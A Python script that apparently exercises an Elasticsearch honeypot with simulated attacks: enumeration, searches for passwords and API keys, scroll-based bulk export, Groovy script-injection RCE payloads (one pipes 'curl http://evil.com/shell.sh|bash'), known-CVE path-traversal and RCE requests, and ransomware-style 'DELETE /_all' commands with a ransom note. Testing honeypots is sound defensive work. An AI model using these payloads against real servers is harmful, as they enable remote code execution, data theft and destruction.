#!/usr/bin/env python3
"""
Elasticsearch Honeypot Attack Demo
==================================
Demonstrates Elasticsearch enumeration and exploitation.
"""
import asyncio
import random
import httpx
import argparse

API_URL = "http://localhost:8000"
DEFAULT_PORT = 9200
TARGET_HOST = "localhost"

# Elasticsearch enumeration paths
ES_ENUM_PATHS = [
    "/",
    "/_cat/indices?v",
    "/_cat/nodes?v",
    "/_cat/health?v",
    "/_cat/master?v",
    "/_cluster/health",
    "/_cluster/stats",
    "/_nodes",
    "/_nodes/stats",
    "/_mapping",
    "/_aliases",
    "/_all/_settings",
    "/_snapshot",
]

# Sensitive data search paths
ES_SEARCH_PATHS = [
    "/_search?q=password",
    "/_search?q=secret",
    "/_search?q=api_key",
    "/_search?q=credit_card",
    "/_all/_search?q=*",
    "/users/_search?q=admin",
    "/logs/_search?q=error",
    "/customers/_search",
    "/.kibana/_search",
]

# Destructive operations
ES_DESTRUCTIVE = [
    "DELETE /_all",
    "DELETE /users",
    "DELETE /production*",
    "PUT /_snapshot/evil_repo",
]

# Script injection payloads (Groovy/Painless RCE)
ES_RCE_PAYLOADS = [
    {
        "script_fields": {
            "exploit": {
                "script": "java.lang.Runtime.getRuntime().exec('id').text"
            }
        }
    },
    {
        "script_fields": {
            "exploit": {
                "script": {
                    "lang": "groovy",
                    "source": "new java.util.Scanner(Runtime.getRuntime().exec('cat /etc/passwd').getInputStream()).useDelimiter('\\\\A').next()"
                }
            }
        }
    },
    {
        "query": {
            "filtered": {
                "query": {"match_all": {}},
                "filter": {
                    "script": {
                        "script": "''.class.forName('java.lang.Runtime').getMethod('exec',''.class).invoke(''.class.forName('java.lang.Runtime').getMethod('getRuntime').invoke(null),'curl http://evil.com/shell.sh|bash')"
                    }
                }
            }
        }
    },
]

# CVE exploits
CVE_EXPLOITS = [
    ("CVE-2014-3120", "/_search?source={\"query\":{\"match_all\":{}},\"script_fields\":{\"exp\":{\"script\":\"import java.util.*;new Scanner(Runtime.getRuntime().exec('id').getInputStream()).useDelimiter('\\\\A').next()\"}}}"),
    ("CVE-2015-1427", "/_search?pretty", {"size":1,"script_fields":{"lupin":{"script":"java.lang.Math.class.forName('java.lang.Runtime').getRuntime().exec('id').getText()"}}}),
    ("CVE-2015-3337", "/_plugin/kopf/../../../../../../../../../etc/passwd"),
    ("CVE-2015-5531", "/_snapshot/test/backdata%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd"),
]

FAKE_IPS = [
    "185.220.101.{}",
    "45.227.253.{}",
    "103.152.118.{}",
    "198.51.100.{}",
    "91.240.118.{}",
]


def random_ip():
    return random.choice(FAKE_IPS).format(random.randint(1, 254))


async def http_request(port: int, path: str, source_ip: str, method: str = "GET", json_data: dict = None):
    """Make HTTP request to honeypot."""
    try:
        async with httpx.AsyncClient(timeout=5.0) as client:
            headers = {"X-Forwarded-For": source_ip}
            url = f"http://{TARGET_HOST}:{port}{path}"
            
            if method == "POST":
                response = await client.post(url, json=json_data, headers=headers)
            elif method == "DELETE":
                response = await client.delete(url, headers=headers)
            else:
                response = await client.get(url, headers=headers)
            return response.status_code
    except:
        return None


async def log_attack(port: int, source_ip: str, attack_type: str, command: str = None, payload: str = None):
    """Log attack directly to API."""
    data = {
        "honeypot_port": port,
        "source_ip": source_ip,
        "source_port": random.randint(30000, 65000),
        "attack_type": attack_type,
        "protocol": "elasticsearch",
    }
    if command:
        data["command"] = command
    if payload:
        data["payload"] = payload[:500]

    async with httpx.AsyncClient(timeout=5.0) as client:
        await client.post(f"{API_URL}/api/attacks/log", json=data)


async def demo_enumeration(port: int):
    """Demonstrate Elasticsearch enumeration."""
    print(f"\n🔎 Elasticsearch Enumeration Demo (Port {port})")
    print("=" * 50)
    print("Simulating cluster and index enumeration...\n")
    
    source_ip = random_ip()
    print(f"  Scanner IP: {source_ip}\n")
    
    for path in ES_ENUM_PATHS:
        status = await http_request(port, path, source_ip)
        status_str = f"[{status}]" if status else "[ERR]"
        print(f"  📡 GET {path:30s} {status_str}")
        await asyncio.sleep(0.2)
    
    print(f"\n✅ Enumerated {len(ES_ENUM_PATHS)} cluster endpoints")


async def demo_data_search(port: int):
    """Demonstrate sensitive data searching."""
    print(f"\n🔍 Elasticsearch Data Search Demo (Port {port})")
    print("=" * 50)
    print("Simulating searches for sensitive data...\n")
    
    source_ip = random_ip()
    
    for path in ES_SEARCH_PATHS:
        status = await http_request(port, path, source_ip)
        status_str = f"[{status}]" if status else "[ERR]"
        
        # Highlight search term
        if "q=" in path:
            term = path.split("q=")[1].split("&")[0]
            print(f"  🔎 Searching for '{term}' {status_str}")
        else:
            print(f"  🔎 GET {path:40s} {status_str}")
        await asyncio.sleep(0.2)
    
    print(f"\n✅ Searched for sensitive data in {len(ES_SEARCH_PATHS)} queries")


async def demo_data_exfiltration(port: int):
    """Demonstrate bulk data exfiltration."""
    print(f"\n📤 Elasticsearch Data Exfiltration Demo (Port {port})")
    print("=" * 50)
    print("Simulating bulk data extraction...\n")
    
    source_ip = random_ip()
    print(f"  Attacker IP: {source_ip}\n")
    
    # Enumerate indices first
    await http_request(port, "/_cat/indices?v", source_ip)
    print("  1️⃣  Listed all indices")
    await asyncio.sleep(0.2)
    
    # Count documents
    await http_request(port, "/users/_count", source_ip)
    print("  2️⃣  Counted documents in 'users' index")
    await asyncio.sleep(0.2)
    
    # Scroll API for bulk export
    scroll_queries = [
        "/users/_search?scroll=5m&size=10000",
        "/_search/scroll?scroll=5m&scroll_id=abc123",
        "/_search/scroll?scroll=5m&scroll_id=abc123",
    ]
    
    print("  3️⃣  Initiating scroll API for bulk export:")
    for query in scroll_queries:
        await log_attack(port, source_ip, "data_exfiltration", command=query)
        print(f"      → {query[:50]}...")
        await asyncio.sleep(0.2)
    
    print(f"\n✅ Demonstrated bulk data exfiltration via scroll API")


async def demo_rce_attempts(port: int):
    """Demonstrate script injection RCE attempts."""
    print(f"\n💀 Elasticsearch RCE Demo (Port {port})")
    print("=" * 50)
    print("Simulating remote code execution via script injection...\n")
    
    source_ip = random_ip()
    
    for i, payload in enumerate(ES_RCE_PAYLOADS, 1):
        await http_request(port, "/_search", source_ip, "POST", payload)
        await log_attack(port, source_ip, "rce_attempt", payload=str(payload)[:200])
        print(f"  🔴 RCE Attempt #{i}: Script injection payload sent")
        await asyncio.sleep(0.3)
    
    print(f"\n✅ Sent {len(ES_RCE_PAYLOADS)} RCE payloads")


async def demo_cve_exploits(port: int):
    """Demonstrate known CVE exploits."""
    print(f"\n🎯 Elasticsearch CVE Exploits Demo (Port {port})")
    print("=" * 50)
    print("Simulating known vulnerability exploitations...\n")
    
    source_ip = random_ip()
    
    for cve, path, *extra in CVE_EXPLOITS:
        json_data = extra[0] if extra else None
        method = "POST" if json_data else "GET"
        
        status = await http_request(port, path, source_ip, method, json_data)
        await log_attack(port, source_ip, "cve_exploit", command=f"{cve}: {path[:50]}")
        
        status_str = f"[{status}]" if status else "[ERR]"
        print(f"\n  🎯 {cve}")
        print(f"     {method} {path[:60]}{'...' if len(path) > 60 else ''}")
        print(f"     Status: {status_str}")
        await asyncio.sleep(0.4)
    
    print(f"\n✅ Attempted {len(CVE_EXPLOITS)} known CVE exploits")


async def demo_destructive(port: int):
    """Demonstrate destructive operations."""
    print(f"\n💣 Elasticsearch Destructive Demo (Port {port})")
    print("=" * 50)
    print("Simulating index deletion/ransomware behavior...\n")
    print("  ⚠️  These are simulated - no actual deletion occurs!\n")
    
    source_ip = random_ip()
    
    # Read indices first (ransom reconnaissance)
    await http_request(port, "/_cat/indices?v", source_ip)
    print("  1️⃣  Enumerating indices...")
    await asyncio.sleep(0.2)
    
    # Create ransom note
    ransom_data = {
        "SEND_BTC_TO": "1AbCdEf123456...",
        "AMOUNT": "5 BTC",
        "EMAIL": "ransom@darkweb.onion",
        "MESSAGE": "Your data has been backed up. Pay to recover."
    }
    await http_request(port, "/READ_ME_TO_RECOVER/_doc/1", source_ip, "POST", ransom_data)
    await log_attack(port, source_ip, "ransomware", command="Created ransom note")
    print("  2️⃣  Created ransom note index...")
    await asyncio.sleep(0.2)
    
    # Delete indices
    for path in ES_DESTRUCTIVE[:3]:
        await log_attack(port, source_ip, "destructive_operation", command=path)
        print(f"  💣 {path}")
        await asyncio.sleep(0.2)
    
    print(f"\n✅ Simulated ransomware/destructive attack pattern")


async def main():
    parser = argparse.ArgumentParser(description="Elasticsearch Honeypot Attack Demo")
    parser.add_argument("--port", type=int, default=DEFAULT_PORT, help="Elasticsearch honeypot port")
    parser.add_argument("--demo", choices=["enum", "search", "exfil", "rce", "cve", "destruct", "all"],
                        default="all", help="Demo type to run")
    args = parser.parse_args()

    print("\n" + "=" * 60)
    print("     ELASTICSEARCH HONEYPOT ATTACK DEMONSTRATION")
    print("=" * 60)
    print(f"Target: http://{TARGET_HOST}:{args.port}")
    print(f"API: {API_URL}")

    if args.demo in ["enum", "all"]:
        await demo_enumeration(args.port)

    if args.demo in ["search", "all"]:
        await demo_data_search(args.port)

    if args.demo in ["exfil", "all"]:
        await demo_data_exfiltration(args.port)

    if args.demo in ["rce", "all"]:
        await demo_rce_attempts(args.port)

    if args.demo in ["cve", "all"]:
        await demo_cve_exploits(args.port)

    if args.demo in ["destruct", "all"]:
        await demo_destructive(args.port)

    print("\n" + "=" * 60)
    print("Demo complete! Check the dashboard for attack logs.")
    print("=" * 60 + "\n")


if __name__ == "__main__":
    asyncio.run(main())
